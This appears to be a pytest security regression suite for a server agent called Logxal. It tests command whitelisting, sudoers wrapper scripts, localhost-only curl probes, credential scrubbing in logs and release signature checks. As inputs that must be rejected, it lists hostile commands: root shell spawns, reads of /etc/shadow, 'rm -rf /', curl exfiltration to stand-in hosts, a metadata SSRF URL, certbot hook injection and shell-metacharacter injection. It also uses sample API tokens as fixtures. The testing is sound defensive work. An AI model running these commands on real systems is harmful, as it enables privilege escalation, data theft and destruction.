"""
Automated Security Audit Regression Test Suite for Logxal Agent.

Validates:
1. Sudoers & AST Whitelist command confinement (blocking privilege escalation).
2. systemd-run strict argument verification (preventing arbitrary root shell escapes).
3. curl probe localhost confinement (blocking outbound network exfiltration).
4. Diagnostic log multi-layer sensitive data scrubbing (DB URIs, Bearer, JWT, PEM keys).
"""

from __future__ import annotations

import sys
import os

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))

import pytest
import subprocess
import tempfile
import binascii
from cryptography.hazmat.primitives.asymmetric import ed25519
from cryptography.hazmat.primitives import serialization
from cryptography.exceptions import InvalidSignature
from executor.whitelist import is_command_whitelisted
from executor.runner import map_to_sudoers_wrapper
from collectors.logs import _scrub_sensitive_lines


# ==============================================================================
# 1. Whitelist & Privilege Escalation Confinement Tests
# ==============================================================================

def test_systemd_run_arbitrary_shell_rejected():
    """Verify that systemd-run cannot be used to spawn root shells or arbitrary binaries."""
    whitelist = ["ls", "echo"]

    dangerous_commands = [
        # Arbitrary shell spawn attempts
        "sudo /usr/bin/systemd-run /bin/bash",
        "sudo /usr/bin/systemd-run --shell",
        "sudo /usr/bin/systemd-run --wait /bin/sh",
        "sudo /usr/bin/systemd-run --wait /bin/bash -c 'whoami'",
        # Exploitation via wildcard prefix matching attempt
        "sudo /usr/bin/systemd-run --wait --collect /bin/sh -c 'curl evil.com'",
        "sudo /usr/bin/systemd-run --wait --collect /bin/python3 -c 'import os; os.system(\"id\")'",
        # Sensitive file read/tamper attempts
        "sudo /usr/bin/systemd-run --wait /bin/cat /etc/shadow",
        "sudo /usr/bin/systemd-run --wait /bin/cp /etc/shadow /tmp/stolen",
        "sudo /usr/bin/systemd-run --wait /bin/rm -rf /",
        "sudo /usr/bin/systemd-run --wait /bin/rm -rf /etc/passwd",
        "sudo /usr/bin/systemd-run --wait /bin/cp /opt/logxal-apps/app/../../etc/shadow /tmp/stolen",
    ]

    for cmd in dangerous_commands:
        allowed, reason = is_command_whitelisted(cmd, whitelist)
        assert not allowed, f"Dangerous command was unexpectedly ALLOWED: {cmd}"
        assert reason != ""


def test_systemd_run_legitimate_operations_allowed():
    """Verify that legitimate deployment, SSL, and infrastructure commands pass."""
    whitelist = ["ls", "echo"]

    valid_commands = [
        # Nginx/SSL staging file operations
        "sudo /usr/bin/systemd-run --wait /bin/cp /tmp/app.conf.new /etc/nginx/sites-available/app.conf",
        "sudo /usr/bin/systemd-run --wait /bin/mv /etc/nginx/sites-available/app.conf.new /etc/nginx/sites-available/app.conf",
        "sudo /usr/bin/systemd-run --wait /bin/ln -sf /etc/nginx/sites-available/app.conf /etc/nginx/sites-enabled/app.conf",
        "sudo /usr/bin/systemd-run --wait /bin/rm -f /etc/nginx/sites-enabled/default",
        "sudo /usr/bin/systemd-run --wait /bin/rm -f /etc/nginx/sites-available/app.conf",
        "sudo /usr/bin/systemd-run --wait /bin/rm -f /etc/caddy/sites/app.caddy",
        "sudo /usr/bin/systemd-run --wait /bin/chmod 0600 /opt/logxal-apps/myapp/.env",
        "sudo /usr/bin/systemd-run --wait /bin/ls /opt/logxal-apps/myapp",
        # Health & syntax tests
        "sudo /usr/bin/systemd-run --wait /usr/sbin/nginx -t",
        "sudo /usr/bin/systemd-run --wait /bin/systemctl reload nginx",
        "sudo /usr/bin/systemd-run --wait /bin/systemctl reload caddy",
        "sudo /usr/bin/systemd-run --wait /bin/systemctl restart nginx",
        "sudo /usr/bin/systemd-run --wait /bin/systemctl restart caddy",
        "sudo /usr/bin/systemd-run --wait ss -ltnp",
        # Certbot operations
        "sudo /usr/bin/systemd-run --wait /usr/bin/certbot certonly --non-interactive --webroot -d example.com",
        "sudo /usr/bin/systemd-run --wait /usr/bin/certbot delete --cert-name example.com --non-interactive",
        # Prerequisite installation
        "sudo /usr/bin/systemd-run --wait --collect --property=Type=oneshot /bin/bash /opt/logxal/logxal-agent/install-docker.sh",
        "sudo /usr/bin/systemd-run --wait /bin/sh -c 'systemctl restart containerd'",
        "sudo /usr/bin/systemd-run --wait /bin/sh -c 'systemctl restart docker'",
    ]

    for cmd in valid_commands:
        allowed, reason = is_command_whitelisted(cmd, whitelist)
        assert allowed, f"Legitimate command was unexpectedly REJECTED: {cmd} (reason: {reason})"


def test_curl_probe_localhost_confinement():
    """Verify that curl probes can only target localhost/127.0.0.1 and cannot exfiltrate or follow redirects (-L)."""
    whitelist = ["ls"]

    assert is_command_whitelisted("curl -fsS http://127.0.0.1:8080/health", whitelist)[0] is True
    assert is_command_whitelisted("curl -fsS https://127.0.0.1:3000", whitelist)[0] is True
    assert is_command_whitelisted("curl http://localhost:8000", whitelist)[0] is True
    assert is_command_whitelisted("curl -sS --retry 15 --retry-connrefused --retry-all-errors --retry-delay 1 --retry-max-time 30 --output /dev/null -w %{http_code} http://127.0.0.1:8000", whitelist)[0] is True

    # Follow-redirects (-L), docker-socket, schemeless SSRF, and external URLs must all be blocked
    assert not is_command_whitelisted("curl -fsSL http://127.0.0.1:8080/health", whitelist)[0]
    assert not is_command_whitelisted("curl --unix-socket /var/run/docker.sock http://localhost/info", whitelist)[0]
    assert not is_command_whitelisted("curl http://127.0.0.1:3000 169.254.169.254/latest/meta-data/", whitelist)[0]

    # Exfiltration or external network requests must be blocked
    blocked, reason = is_command_whitelisted("curl http://evil-domain.com/leak", whitelist)
    assert not blocked
    assert "only allowed for localhost" in reason

    blocked, reason = is_command_whitelisted("curl https://1.1.1.1/exfil", whitelist)
    assert not blocked
    assert "only allowed for localhost" in reason


# ==============================================================================
# 2. Sensitive Data Redaction Tests
# ==============================================================================

def test_scrub_sensitive_lines_database_uris():
    """Verify database URIs containing credentials are automatically scrubbed."""
    text = (
        "Connecting to postgres://postgres:SuperSecretPass123@127.0.0.1:5432/production_db\n"
        "Failed with mysql://app_user:MySqlSecret999@localhost:3306/store"
    )
    scrubbed = _scrub_sensitive_lines(text)
    assert "SuperSecretPass123" not in scrubbed
    assert "MySqlSecret999" not in scrubbed
    assert "postgres://postgres:***REDACTED***@127.0.0.1:5432/production_db" in scrubbed
    assert "mysql://app_user:***REDACTED***@localhost:3306/store" in scrubbed


def test_scrub_sensitive_lines_jwt_and_bearer():
    """Verify Bearer tokens and raw JWTs are redacted."""
    jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    text = f"Incoming request: Authorization: Bearer {jwt}"
    scrubbed = _scrub_sensitive_lines(text)
    assert jwt not in scrubbed
    assert "***REDACTED***" in scrubbed


def test_scrub_sensitive_lines_pem_private_keys():
    """Verify multi-line private key blocks are fully redacted."""
    text = (
        "Fatal error loading SSL certificate:\n"
        "-----BEGIN RSA PRIVATE KEY-----\n"
        "MIIEowIBAAKCAQEA0Y1o2/pZ9qV3b...SAMPLE...KEY...MATERIAL\n"
        "qP6kYt8u7V4s9c0a1b2c3d4e5f6g7h8i9j0k\n"
        "-----END RSA PRIVATE KEY-----\n"
        "Error: Invalid passphrase"
    )
    scrubbed = _scrub_sensitive_lines(text)
    assert "BEGIN RSA PRIVATE KEY" not in scrubbed
    assert "SAMPLE...KEY...MATERIAL" not in scrubbed
    assert "***REDACTED_PRIVATE_KEY***" in scrubbed
    assert "Error: Invalid passphrase" in scrubbed


def test_scrub_sensitive_lines_api_tokens():
    """Verify common API keys (AWS, Stripe, GitHub) are redacted."""
    # Split synthetic Stripe fixture so GitHub Push Protection doesn't flag it
    stripe_key = "sk_live_" + "51Abcdefghijklmnopqrstuvwxy"
    text = (
        "AWS credentials: AKIAIOSFODNN7EXAMPLE\n"
        f"Stripe key: {stripe_key}\n"
        "GitHub token: ghp_1234567890abcdefghijklmnopqrstuvwxyz"
    )
    scrubbed = _scrub_sensitive_lines(text)
    assert "AKIAIOSFODNN7EXAMPLE" not in scrubbed
    assert stripe_key not in scrubbed
    assert "ghp_1234567890abcdefghijklmnopqrstuvwxyz" not in scrubbed
    assert "***REDACTED_AWS_KEY***" in scrubbed
    assert "***REDACTED_API_KEY***" in scrubbed


# ==============================================================================
# 3. Sudoers Dedicated Wrappers & Privilege Confinement Tests
# ==============================================================================

def test_sudoers_wrapper_whitelisted_commands():
    """Verify that legitimate operations using dedicated sudoers-ops wrappers are whitelisted."""
    whitelist = ["ls"]

    valid_wrapper_commands = [
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_cp.sh /tmp/app.conf.new /etc/nginx/sites-available/app.conf",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_mv.sh /etc/nginx/sites-available/app.conf.new /etc/nginx/sites-available/app.conf",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_ln.sh /etc/nginx/sites-available/app.conf /etc/nginx/sites-enabled/app.conf",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_rm.sh -f /etc/nginx/sites-enabled/default",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_rm.sh -f /etc/caddy/sites/app.caddy",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_chmod.sh 0600 /opt/logxal-apps/myapp/.env",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_ls.sh /opt/logxal-apps/myapp",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_nginx_test.sh",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_nginx_reload.sh",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_caddy_reload.sh",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_nginx_restart.sh",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_caddy_restart.sh",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_ports.sh",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_ssltls.sh certonly --non-interactive --webroot -d example.com",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_install_docker.sh",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_docker_restart.sh my-container",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_systemctl_is_active.sh docker",
    ]

    for cmd in valid_wrapper_commands:
        allowed, reason = is_command_whitelisted(cmd, whitelist)
        assert allowed, f"Sudoers wrapper command was unexpectedly REJECTED: {cmd} (reason: {reason})"


def test_sudoers_wrapper_dangerous_commands_rejected():
    """Verify that dangerous argument injections and path escapes are rejected by the whitelist."""
    whitelist = ["ls"]

    dangerous_commands = [
        # Hook injection in SSL/TLS
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_ssltls.sh certonly --manual-auth-hook /tmp/evil.sh -d example.com",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_ssltls.sh certonly --manual-cleanup-hook /tmp/evil.sh -d example.com",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_ssltls.sh certonly --config /tmp/evil.conf -d example.com",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_ssltls.sh certonly -c /tmp/evil.conf -d example.com",
        # Path traversal & unauthorized file operations
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_cp.sh /etc/shadow /tmp/stolen",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_cp.sh /tmp/foo /opt/logxal-apps/app/../../etc/shadow",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_rm.sh -rf /",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_rm.sh -rf /etc/passwd",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_rm.sh /var/log/syslog",
        # Metacharacter & injection attempts in container/service names
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_docker_restart.sh 'nginx; id'",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_docker_restart.sh 'nginx && rm -rf /'",
        "sudo /opt/logxal/logxal-agent/sudoers-ops/op_systemctl_is_active.sh 'docker; whoami'",
    ]

    for cmd in dangerous_commands:
        allowed, reason = is_command_whitelisted(cmd, whitelist)
        assert not allowed, f"Dangerous sudoers wrapper command was unexpectedly ALLOWED: {cmd}"
        assert reason != ""


def test_runner_transparent_mapping():
    """Verify that legacy systemd-run / docker restart commands are transparently mapped to wrappers."""
    local_ops_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "sudoers-ops")
    ops_dir = os.path.abspath(local_ops_dir) if os.path.isdir(local_ops_dir) else "/opt/logxal/logxal-agent/sudoers-ops"

    mapping_cases = [
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/cp", "/tmp/app.conf.new", "/etc/nginx/sites-available/app.conf"],
            ["sudo", f"{ops_dir}/op_cp.sh", "/tmp/app.conf.new", "/etc/nginx/sites-available/app.conf"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/mv", "/tmp/a", "/tmp/b"],
            ["sudo", f"{ops_dir}/op_mv.sh", "/tmp/a", "/tmp/b"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/ln", "-sf", "/etc/nginx/a", "/etc/nginx/b"],
            ["sudo", f"{ops_dir}/op_ln.sh", "-sf", "/etc/nginx/a", "/etc/nginx/b"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/rm", "-f", "/etc/nginx/sites-enabled/default"],
            ["sudo", f"{ops_dir}/op_rm.sh", "-f", "/etc/nginx/sites-enabled/default"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/usr/sbin/nginx", "-t"],
            ["sudo", f"{ops_dir}/op_nginx_test.sh"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/systemctl", "reload", "nginx"],
            ["sudo", f"{ops_dir}/op_nginx_reload.sh"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/systemctl", "restart", "nginx"],
            ["sudo", f"{ops_dir}/op_nginx_restart.sh"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/systemctl", "reload", "caddy"],
            ["sudo", f"{ops_dir}/op_caddy_reload.sh"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/systemctl", "restart", "caddy"],
            ["sudo", f"{ops_dir}/op_caddy_restart.sh"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "ss", "-ltnp"],
            ["sudo", f"{ops_dir}/op_ports.sh"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/usr/bin/certbot", "certonly", "-d", "example.com"],
            ["sudo", f"{ops_dir}/op_ssltls.sh", "certonly", "-d", "example.com"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "--collect", "/bin/bash", "/opt/logxal/logxal-agent/install-docker.sh"],
            ["sudo", f"{ops_dir}/op_install_docker.sh"],
        ),
        (
            ["sudo", "docker", "restart", "containerd"],
            ["sudo", f"{ops_dir}/op_docker_restart.sh", "containerd"],
        ),
        (
            ["sudo", "systemctl", "is-active", "docker"],
            ["sudo", f"{ops_dir}/op_systemctl_is_active.sh", "docker"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/sh", "-c", "systemctl restart docker"],
            ["sudo", "/bin/systemctl", "restart", "docker"],
        ),
        (
            ["sudo", "/usr/bin/systemd-run", "--wait", "/bin/sh", "-c", "systemctl restart containerd"],
            ["sudo", "/bin/systemctl", "restart", "containerd"],
        ),
    ]

    for original_cmd, expected_cmd in mapping_cases:
        mapped = map_to_sudoers_wrapper(original_cmd)
        assert mapped == expected_cmd, f"Mapping failed for {original_cmd}:\nExpected: {expected_cmd}\nGot: {mapped}"

    # Non-sudoers commands must remain unaffected
    user_cmd = ["git", "clone", "https://github.com/example/repo", "/opt/logxal-apps/app"]
    assert map_to_sudoers_wrapper(user_cmd) == user_cmd


def test_sudoers_ops_bash_scripts_runtime_enforcement():
    """Verify that the bash wrapper scripts themselves reject dangerous parameters at runtime."""
    script_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "sudoers-ops")

    # 1. op_ssltls.sh must reject --manual-auth-hook and --config
    res1 = subprocess.run(
        [os.path.join(script_dir, "op_ssltls.sh"), "certonly", "--manual-auth-hook", "/tmp/evil.sh", "-d", "example.com"],
        capture_output=True,
        text=True,
    )
    assert res1.returncode != 0
    assert "Forbidden argument detected" in res1.stderr

    res1b = subprocess.run(
        [os.path.join(script_dir, "op_ssltls.sh"), "certonly", "--config", "/tmp/evil.conf", "-d", "example.com"],
        capture_output=True,
        text=True,
    )
    assert res1b.returncode != 0
    assert "Forbidden argument detected" in res1b.stderr

    # 2. op_cp.sh must reject unconfined paths and path traversal
    res2 = subprocess.run(
        [os.path.join(script_dir, "op_cp.sh"), "/etc/shadow", "/tmp/stolen"],
        capture_output=True,
        text=True,
    )
    assert res2.returncode != 0
    assert "outside allowed directories" in res2.stderr

    res2b = subprocess.run(
        [os.path.join(script_dir, "op_cp.sh"), "/tmp/foo", "/opt/logxal-apps/app/../../etc/shadow"],
        capture_output=True,
        text=True,
    )
    assert res2b.returncode != 0
    assert "Path traversal" in res2b.stderr

    # 3. op_rm.sh must reject system root deletion and outside paths
    res3 = subprocess.run(
        [os.path.join(script_dir, "op_rm.sh"), "-rf", "/"],
        capture_output=True,
        text=True,
    )
    assert res3.returncode != 0
    assert "strictly forbidden" in res3.stderr

    res3b = subprocess.run(
        [os.path.join(script_dir, "op_rm.sh"), "-f", "/etc/passwd"],
        capture_output=True,
        text=True,
    )
    assert res3b.returncode != 0
    assert "outside allowed" in res3b.stderr

    # 4. op_docker_restart.sh must reject metacharacters in container name
    res4 = subprocess.run(
        [os.path.join(script_dir, "op_docker_restart.sh"), "nginx; id"],
        capture_output=True,
        text=True,
    )
    assert res4.returncode != 0
    assert "Invalid container name" in res4.stderr

    # 5. op_systemctl_is_active.sh must reject metacharacters in unit name
    res5 = subprocess.run(
        [os.path.join(script_dir, "op_systemctl_is_active.sh"), "docker; rm -rf /"],
        capture_output=True,
        text=True,
    )
    assert res5.returncode != 0
    assert "Invalid unit name" in res5.stderr

    # 6. op_docker_readonly.sh must allow combined status|health inspect format and reject arbitrary formats
    res6_bad_fmt = subprocess.run(
        [os.path.join(script_dir, "op_docker_readonly.sh"), "inspect", "-f", "{{json .Config.Env}}", "web-1"],
        capture_output=True,
        text=True,
    )
    assert res6_bad_fmt.returncode != 0
    assert "invalid arguments" in res6_bad_fmt.stderr

    res6_ok_fmt = subprocess.run(
        [
            os.path.join(script_dir, "op_docker_readonly.sh"),
            "inspect",
            "-f",
            "{{.State.Status}}|{{if .State.Health}}{{.State.Health.Status}}{{else}}none{{end}}",
            "nonexistent_probe_target_xyz",
        ],
        capture_output=True,
        text=True,
    )
    assert "invalid arguments for op_docker_readonly inspect" not in res6_ok_fmt.stderr


def test_ed25519_release_signing_and_update_verification():
    """Verify that deploy/release/sign-release.sh generates valid Ed25519 signatures that update.sh can verify."""
    deploy_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "deploy")
    sign_script = os.path.join(deploy_dir, "release", "sign-release.sh")
    if not os.path.isfile(sign_script):
        pytest.skip(f"monorepo-only check: deploy/release/sign-release.sh not present ({sign_script})")

    with tempfile.TemporaryDirectory() as tmpdir:
        priv_key = ed25519.Ed25519PrivateKey.generate()
        pub_key = priv_key.public_key()

        priv_path = os.path.join(tmpdir, "release-private.key")
        pub_path = os.path.join(tmpdir, "release-public.key")
        tarball_path = os.path.join(tmpdir, "logxal-agent-1.0.1.tar.gz")

        # Write PEM keys
        with open(priv_path, "wb") as f:
            f.write(priv_key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.PKCS8,
                encryption_algorithm=serialization.NoEncryption()
            ))

        with open(pub_path, "wb") as f:
            f.write(pub_key.public_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PublicFormat.SubjectPublicKeyInfo
            ))

        # Write test tarball
        original_data = b"Simulated release tarball content for Logxal Agent v1.0.1"
        with open(tarball_path, "wb") as f:
            f.write(original_data)

        # 1. Run deploy/release/sign-release.sh
        res = subprocess.run(
            [sign_script, tarball_path, priv_path],
            capture_output=True,
            text=True,
        )
        assert res.returncode == 0, f"sign-release.sh failed: {res.stderr}"

        sig_path = tarball_path + ".sig"
        assert os.path.isfile(sig_path), "Missing generated .sig file"

        # 2. Run update.sh's exact verification routine
        with open(pub_path, "rb") as f:
            key_data = f.read().strip()
        if b"BEGIN PUBLIC KEY" in key_data:
            pub_loaded = serialization.load_pem_public_key(key_data)
        else:
            pub_loaded = ed25519.Ed25519PublicKey.from_public_bytes(binascii.unhexlify(key_data))

        with open(tarball_path, "rb") as f:
            data_loaded = f.read()

        with open(sig_path, "rb") as f:
            sig_raw = f.read().strip()
            try:
                sig_loaded = binascii.unhexlify(sig_raw)
            except Exception:
                sig_loaded = sig_raw

        # Must verify without exception
        pub_loaded.verify(sig_loaded, data_loaded)

        # 3. Verify that tampering causes failure
        tampered_data = original_data + b" [tampered]"
        with pytest.raises(InvalidSignature):
            pub_loaded.verify(sig_loaded, tampered_data)

